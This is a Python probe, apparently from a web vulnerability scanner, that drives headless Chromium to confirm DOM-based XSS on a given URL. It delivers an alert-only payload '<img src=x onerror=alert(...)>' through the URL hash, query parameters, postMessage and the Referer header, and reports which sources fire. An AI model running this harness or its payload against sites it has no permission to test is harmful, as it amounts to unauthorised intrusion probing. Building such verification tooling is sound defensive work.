#!/usr/bin/env python3
"""DOM XSS source→sink verification in a real browser (CDP).

Static JS analysis (backend js_analyzer) marks "sink perigoso" and even
hypothesizes "triggerable via location.hash" — but only a real browser can
prove the chain source → sink EXECUTES. For each case received, this probe
drives a headless Chromium through the actual source mechanism and checks
whether alert()/confirm()/prompt() really fired:

  hash        → navigate BASE#<img src=x onerror=alert(...)>
  search:P    → navigate BASE?P=<img src=x onerror=alert(...)>
  postMessage → navigate BASE, then window.postMessage(payload, '*')
  referrer    → navigate BASE with Referer carrying the payload

argv[1] BASE_URL   page where the vulnerable JS runs (usually the app root)
argv[2] CASES      csv of cases: hash | search:<param> | postMessage | referrer
argv[3] SINKS      csv of sinks found statically (reporting only)

Prints JSON: {"tested": N, "triggered": [{"source":..., "param":...,
"test_url"/"detail":..., "payload":...}]}
"""
import asyncio
import json
import os
import subprocess
import sys
import time
import urllib.parse
import urllib.request

import websockets

BASE = sys.argv[1] if len(sys.argv) > 1 else ""
CASES = [c for c in (sys.argv[2].split(",") if len(sys.argv) > 2 else []) if c.strip()]
SINKS = [s for s in (sys.argv[3].split(",") if len(sys.argv) > 3 else []) if s.strip()]

PAYLOAD = "<img src=x onerror=alert('skdDOM')>"

HOOK_JS = """
(function(){
  window.__xss_triggered = false;
  var mark = function(){ window.__xss_triggered = true; };
  window.alert = mark;
  window.confirm = function(){ mark(); return true; };
  window.prompt = function(){ mark(); return null; };
})();
"""

udir = f"/tmp/cdp-domxss-{os.getpid()}"
proc = subprocess.Popen(
    ["chromium", "--headless=new", "--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage",
     f"--user-data-dir={udir}", "--remote-debugging-port=9225", "about:blank"],
    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
)


def ws_url():
    for _ in range(15):
        try:
            data = json.load(urllib.request.urlopen("http://localhost:9225/json", timeout=2))
            for t in data:
                if t.get("type") == "page":
                    return t["webSocketDebuggerUrl"]
        except Exception:  # noqa: BLE001
            time.sleep(1)
    return None


def _hash_url(payload: str) -> str:
    return BASE.split("#", 1)[0] + "#" + payload


def _search_url(param: str, payload: str) -> str:
    parsed = urllib.parse.urlparse(BASE)
    params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    params = [(k, v) for k, v in params if k != param] + [(param, payload)]
    return urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(params)))


def _referrer_url(payload: str) -> str:
    return "https://domxss-source.invalid/?" + urllib.parse.quote(payload)


async def main() -> None:
    wsu = ws_url()
    if not wsu:
        print(json.dumps({"error": "no CDP target"}))
        return
    triggered: list[dict[str, str]] = []
    tested = 0
    async with websockets.connect(wsu, max_size=None) as ws:
        _id = 0

        async def send(method, params=None):
            nonlocal _id
            _id += 1
            await ws.send(json.dumps({"id": _id, "method": method, "params": params or {}}))
            return _id

        async def pump(seconds, want_id=None):
            result = None
            end = time.time() + seconds
            while time.time() < end:
                try:
                    msg = json.loads(await asyncio.wait_for(ws.recv(), timeout=1.5))
                except asyncio.TimeoutError:
                    continue
                except Exception:  # noqa: BLE001
                    break
                if want_id is not None and msg.get("id") == want_id:
                    result = (msg.get("result", {}).get("result", {}) or {}).get("value")
                    return result
            return result

        async def evaluate(expr, budget=3):
            i = await send("Runtime.evaluate", {"expression": expr, "returnByValue": True})
            return await pump(budget, want_id=i)

        async def navigate_and_check(url, referrer=None):
            params = {"url": url}
            if referrer:
                params["referrer"] = referrer
            await send("Page.navigate", params)
            await pump(3.0)
            fired = await evaluate("window.__xss_triggered === true", budget=2)
            await evaluate("window.__xss_triggered = false", budget=1)
            return bool(fired)

        for m in ("Page.enable", "Runtime.enable"):
            await send(m)
        await send("Page.addScriptToEvaluateOnNewDocument", {"source": HOOK_JS})

        for case in CASES[:20]:
            source, _, param = case.partition(":")
            source = source.strip()
            tested += 1
            if source == "hash":
                test_url = _hash_url(PAYLOAD)
                if await navigate_and_check(test_url):
                    triggered.append({"source": "location.hash", "test_url": test_url, "payload": PAYLOAD})
            elif source == "search" and param:
                test_url = _search_url(param.strip(), PAYLOAD)
                if await navigate_and_check(test_url):
                    triggered.append({"source": "location.search", "param": param.strip(),
                                      "test_url": test_url, "payload": PAYLOAD})
            elif source == "postMessage":
                await send("Page.navigate", {"url": BASE})
                await pump(3.0)
                for variant in (PAYLOAD, json.dumps({"html": PAYLOAD})):
                    script = f"window.postMessage({json.dumps(variant)}, '*')"
                    await evaluate(script, budget=1)
                    await pump(1.5)
                    fired = await evaluate("window.__xss_triggered === true", budget=2)
                    if fired:
                        triggered.append({"source": "postMessage", "detail": script, "payload": variant})
                        break
                    await evaluate("window.__xss_triggered = false", budget=1)
            elif source == "referrer":
                if await navigate_and_check(BASE, referrer=_referrer_url(PAYLOAD)):
                    triggered.append({"source": "document.referrer", "test_url": BASE,
                                      "detail": f"Referer: {_referrer_url(PAYLOAD)}", "payload": PAYLOAD})

    print(json.dumps({"tested": tested, "triggered": triggered, "sinks": SINKS}, indent=2))


try:
    asyncio.run(main())
finally:
    proc.kill()
